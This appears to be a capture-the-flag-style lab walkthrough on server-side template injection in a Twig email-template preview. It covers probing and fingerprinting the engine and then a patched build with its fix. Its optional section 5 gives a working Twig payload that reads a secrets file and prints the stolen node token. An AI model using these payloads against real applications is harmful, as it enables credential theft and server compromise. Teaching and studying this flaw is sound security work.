# SSTI-02 · Email template preview: identify the engine

**Account:** `tom.becker` (designer) · **Feature:** Templates → Email templates → Preview ·
**Request:** `POST /templates/preview` (`subject`, `body`) · **Engine:** Twig 3.31.1 on PHP 8.3.37

Every payload and result below was run against the vulnerable and the secure build of the `render-mail`
service. The node token shown is from a test run; yours differs after every reset.

## 1. Find the merge-tag feature

Open **Templates → Email templates**, pick a template such as *Invoice reminder* and use **Preview**. The body is plain text with
merge tags:

```text
Hi {customer.first_name},

This is a friendly reminder that invoice {invoice.number} is due on {invoice.due_date}.
```

The preview shows `Hi Jordan,` and the sample invoice. Personalisation features like this are often
implemented with a template engine, which makes them a classic place to look for SSTI.

## 2. Probe for evaluation

Replace the body with each probe in turn and preview it:

| Body | Preview shows | Meaning |
|---|---|---|
| `{{7*7}}` | `49` | Something evaluated `{{ … }}` on the server. |
| `${7*7}` | `${7*7}` | Not an `${ }` engine (FreeMarker, Velocity, Spring EL). |
| `<%= 7*7 %>` | `<%= 7*7 %>` | Not ERB or EJS. |

## 3. Identify the engine

The `{{ }}` family includes Jinja2, Twig, Nunjucks and others. Two probes narrow it down:

| Body | Preview shows | Meaning |
|---|---|---|
| `{{7*'7'}}` | `49` | Twig converts the string `'7'` to a number. Jinja2 would repeat the string: `7777777`. |
| `{{7\|add:7}}` | `Template error: Unknown "add" filter (line 1).` | Not Django (where `add` is a built-in filter); the wording is Twig's. |
| `{{ _self }}` | `body (string template 1a627d94…)` | Twig's name for a template compiled from a string. |
| `{{ constant('Twig\\Environment::VERSION') }}` | `3.31.1` | Confirmed: Twig. |

## 4. Complete the lab

The lab page shows two numbers for this reset, for example 4817 and 2903. Preview this body:

```text
{{ 4817*2903 }}
```

The preview shows `13983751`, computed by the server. Then open **Check your solution** on the lab page and
choose **Twig**. The lab is solved when both have been observed.

## 5. Going further (not needed to solve the lab)

This Twig environment is not sandboxed. In Twig 3.31.1 the `map`, `filter`, `sort` and `reduce` filters
still accept a PHP function name as a string outside the sandbox (deprecated since Twig 3.15, but it still
works). The function receives `(value, key)`, so functions that accept extra arguments work:

```text
{{ ['/srv/worker/secrets/node-token']|map('file_get_contents')|join }}
```

returned the rendering service's node token (`e543ad79a50c68d76fc85c911e8e70fc` in our run). Single-argument
functions such as `strtoupper` fail with `strtoupper() expects exactly 1 argument, 2 given`.

## 6. The secure build

Switch the lab to **Run against the patched build** and repeat the probes. Every one of them is shown exactly
as written (`{{7*7}}`, `{{ 4817*2903 }}`, …): the body is data. Only the documented merge tags are replaced,
by value, and the result is HTML-encoded. Nothing is compiled as a template, so the server never computes
the product and the lab stays unsolved.

## Root cause and fix

The merge-tag feature translated `{customer.first_name}` into `{{ customer.first_name }}` and compiled the
whole message with `createTemplate()`. The fix is not a better regular expression or a filter: it is to stop
compiling user text at all, and to substitute allow-listed values into it with context-aware encoding.
